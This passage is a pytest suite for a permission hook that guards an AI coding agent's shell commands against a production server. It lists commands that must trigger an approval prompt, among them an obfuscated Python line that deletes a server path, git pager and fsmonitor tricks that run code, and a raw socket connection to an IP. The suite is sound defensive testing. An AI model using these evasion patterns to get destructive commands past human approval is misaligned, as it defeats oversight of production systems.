    assert mainnet_guard.pre(io.StringIO(json.dumps(ev))) == 0
    out = json.loads(capsys.readouterr().out)["hookSpecificOutput"]
    assert out["hookEventName"] == "PreToolUse" and out["permissionDecision"] == "ask"


def test_a_read_prints_nothing(capsys):
    ev = {"tool_name": "Bash", "tool_input": {"command": "ssh vps-mainnet 'uptime'"}}
    assert mainnet_guard.pre(io.StringIO(json.dumps(ev))) == 0
    assert capsys.readouterr().out == ""


def test_a_broken_event_never_blocks(capsys):
    assert mainnet_guard.pre(io.StringIO("not json")) == 0
    assert capsys.readouterr().out == ""


def test_a_merge_asks_nothing_and_nothing_is_recorded(capsys):
    """Vincent, 2026-11-30: « arrete completement de me demander de valider des commandes » — a merge destroys nothing:
    the merge script judges the head it was given, the auto mode rules let a ratified one run only on his words."""
    call = f'scripts/merge_when_green.sh 1568 --ratified "ok" --ratified-head {HEAD}'
    ev = {"tool_input": {"command": call}}
    assert mainnet_guard.pre(io.StringIO(json.dumps(ev))) == 0
    assert mainnet_guard.post(io.StringIO(json.dumps(ev))) == 0
    assert capsys.readouterr().out == ""


def test_the_hooks_are_registered():
    hooks = json.loads((ROOT / ".claude" / "settings.json").read_text())["hooks"]
    pre = [h["command"] for m in hooks["PreToolUse"] if m["matcher"] == "Bash" for h in m["hooks"]]
    post = [h["command"] for m in hooks["PostToolUse"] if m["matcher"] == "Bash" for h in m["hooks"]]
    assert any("mainnet_guard.py\" pre" in c for c in pre) and any("mainnet_guard.py\" post" in c for c in post)


#: THE SECURITY REVIEW READ ON 2026-12-01 (main since #1605): the guard was open by default — inline code given to an
#: interpreter, or an unknown program, passed when no destructive word was recognised in it. Vincent's « ok » on the
#: recommendation: no click for a gesture that destroys nothing, but these ask by default.
CLOSED_BY_DEFAULT = [
    # 1. inline code given to an interpreter on the machine, whatever it says
    "ssh vps-mainnet \"python3 -c 'import json; print(json.load(open(\\\"/srv/x\\\")))'\"",
    f"{KIT} 'cd {ETC} && python3 -c \"import json;print(json.load(open(\\\"go.json\\\")))\"'",
    "ssh vps-mainnet \"python3 -c 'getattr(__import__(\\\"o\\\"+\\\"s\\\"), \\\"rem\\\"+\\\"ove\\\")(\\\"/srv/x\\\")'\"",
    "ssh vps-mainnet \"python3 -I -c 'print(1)'\"",
    "ssh vps-mainnet \"/usr/bin/python3 -c 'print(1)'\"",
    "ssh vps-mainnet \"/srv/openinterests-mainnet/current/.venv/bin/python -c 'print(1)'\"",
    "ssh vps-mainnet 'python3 - <<EOF\nprint(1)\nEOF'",
    f"{KIT} 'python3' <<'EOF'\nprint(1)\nEOF",
    "ssh vps-mainnet \"perl -e 'print 1'\"",
    "ssh vps-mainnet \"perl -ne 'print' /srv/x\"",
    "ssh vps-mainnet \"node -e 'console.log(1)'\"",
    "ssh vps-mainnet \"node --eval 'console.log(1)'\"",
    "ssh vps-mainnet \"ruby -e 'puts 1'\"",
    "ssh vps-mainnet \"php -r 'echo 1;'\"",
    "ssh vps-mainnet 'awk \"{print}\" /srv/x'",
    "ssh vps-mainnet \"awk '{print \\$1}' /var/lib/openinterests-mainnet/x.log\"",
    "ssh vps-mainnet \"journalctl -u x | awk 'BEGIN{getline; print}'\"",
    "ssh vps-mainnet \"busybox awk '{print}' /srv/x\"",
    "ssh vps-mainnet \"lua -e 'print(1)'\"",
    "ssh vps-mainnet 'git -c core.pager=sh log'",
    "ssh vps-mainnet 'git -c core.fsmonitor=/root/x status'",
    "ssh vps-mainnet 'git -C /srv/x grep -O/root/x foo'",
    # 2. an unknown program that names a folder of Mainnet
    "ssh vps-mainnet 'openinterests-repair /var/lib/openinterests-mainnet/journal.jsonl'",
    "ssh vps-mainnet 'mytool --db=/var/lib/openinterests-mainnet/x.db'",
    "ssh vps-mainnet 'mytool /srv/openinterests-mainnet/current'",
    f"ssh vps-mainnet 'mytool {ETC}/go.json'",
    "ssh vps-mainnet 'cd /var/lib/openinterests-mainnet && mytool journal.jsonl'",
    "ssh vps-mainnet 'mytool /tmp/../srv/x'",
    "ssh vps-mainnet 'mytool /var/lib/openinterests-mainnet/*'",
    "ssh vps-mainnet 'mytool /var/*'",
    "ssh vps-mainnet 'mytool $DIR/x'",
    "ssh vps-mainnet 'ls /srv | xargs mytool'",
    "ssh vps-mainnet '/usr/local/bin/mytool /srv/x'",
    f"ssh vps-mainnet 'mytool {CLONE}/deploy/mainnet-swap.sh'",
    f"ssh vps-mainnet 'python3 -m json.tool {ETC}/trading.env'",
    # 3. git that writes a file through its own option
    "ssh vps-mainnet 'git -C /root/openinterests diff --output=/root/x.patch'",
    "ssh vps-mainnet 'git -C /root/openinterests diff --output /root/openinterests/src/x.py'",
    "ssh vps-mainnet 'git -C /srv/x log -p --output=/srv/y'",
    "ssh vps-mainnet 'git -C /srv/x format-patch -o /srv/y HEAD~1'",
]


@pytest.mark.parametrize("command", CLOSED_BY_DEFAULT)
def test_inline_code_an_unknown_program_on_mainnet_s_folders_or_a_git_output_asks(command):
    assert _reason(command), command


#: WHAT STAYS WITHOUT A CLICK: the reads, the installer's check and inspect, the decided swap, a local parser of a read
STAYS = [
    f"{KIT} 'readlink -f /srv/openinterests-mainnet/current'",
    f"{KIT} 'cat {ETC}/go.json; ls -la {ETC}/proofs; tail -20 /var/lib/openinterests-mainnet/x.log'",
    f"{KIT} 'grep -c x /srv/openinterests-mainnet/current/src/oi.css; du -sh /var/lib/openinterests-mainnet'",
    f"{KIT} 'journalctl -u openinterests-mainnet-web --since -1h | tail -20'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh check'",
    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh inspect'",
    f"{KIT} '{SWAP} bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'",
    f"{KIT} 'cd {CLONE} && PYTHONPATH=src python3 scripts/machine/incidents.py check'",
    f"ssh vps-mainnet 'python3 -m json.tool {ETC}/go.json'",
    "ssh vps-mainnet 'openinterests-status --json'",
    "ssh vps-mainnet 'cd /srv/openinterests-mainnet && openinterests-status --json'",
    "ssh vps-mainnet 'mytool /tmp/x'",
    f"ssh vps-mainnet 'git -C {CLONE} diff --stat HEAD~1; git -C {CLONE} diff --output=/tmp/x.patch'",
    f"{KIT} 'cat {ETC}/go.json' | python3 -c 'import json,sys; print(json.load(sys.stdin)[\"scope\"])'",
    f"{KIT} 'journalctl -u openinterests-mainnet-web -n 50' | awk '{{print $1}}'",
]


@pytest.mark.parametrize("command", STAYS)
def test_the_gestures_without_a_click_stay_without_one(command):
    assert _reason(command) is None, _reason(command)


@pytest.mark.parametrize("command", [
    "python3 -c 'print(\"vps-mainnet\")'",
    "python3 -c 'import socket; socket.create_connection((\"104.223.114.59\", 22))'",
    "awk 'BEGIN{print \"mnew\"}'",
    "perl -e 'print qq(~/.cache/openinterests/mainnet-gestes/acces/id_ed25519_mnew)'",
])
def test_local_inline_code_that_names_the_machine_or_its_kit_asks(command):
    assert _reason(command), command


def test_without_main_s_auto_mode_rules_every_mainnet_command_asks():
    """The check #1605 removed, back: until main's auto mode rules are installed, the classifier would judge alone."""
    for command in (f"{KIT} 'readlink -f /srv/openinterests-mainnet/current'",
                    f"{KIT} 'bash {CLONE}/deploy/mainnet-env.sh check'",
                    f"{KIT} '{SWAP} bash {CLONE}/deploy/mainnet-swap.sh {MAIN_SHA}'"):
        assert "auto mode rules" in _reason(command, installed=False)
        assert _reason(command, installed=True) is None
    assert _reason("git status --short", installed=False) is None          # Mainnet unnamed: not this guard's


def test_rules_installed_compares_the_user_s_rules_with_github_s_main(monkeypatch):
    import auto_mode
    monkeypatch.undo()
    monkeypatch.setattr(mainnet_guard, "main_ref", lambda force=False: mainnet_guard.REF)
    seen = {}

    def main_rules(ref="origin/main", **_):
        seen["ref"] = ref
        return {"allow": []}
    monkeypatch.setattr(auto_mode, "main_rules", main_rules)
    monkeypatch.setattr(auto_mode, "check", lambda rules=None: "" if rules() == {"allow": []} else "x")
    assert mainnet_guard.rules_installed() is True and seen["ref"] == mainnet_guard.REF
    monkeypatch.setattr(auto_mode, "check", lambda rules=None: "AUTO MODE RULES NOT INSTALLED")
    assert mainnet_guard.rules_installed() is False


def test_an_error_reading_the_rules_asks(monkeypatch, capsys):
    """Fails closed: GitHub unreachable, the installed rules cannot be compared with main's."""
    def boom():
        raise RuntimeError("GitHub's main not readable")
    monkeypatch.setattr(mainnet_guard, "rules_installed", boom)
    ev = {"tool_input": {"command": "ssh vps-mainnet 'uptime'"}}
    mainnet_guard.pre(io.StringIO(json.dumps(ev)))
    assert json.loads(capsys.readouterr().out)["hookSpecificOutput"]["permissionDecision"] == "ask"
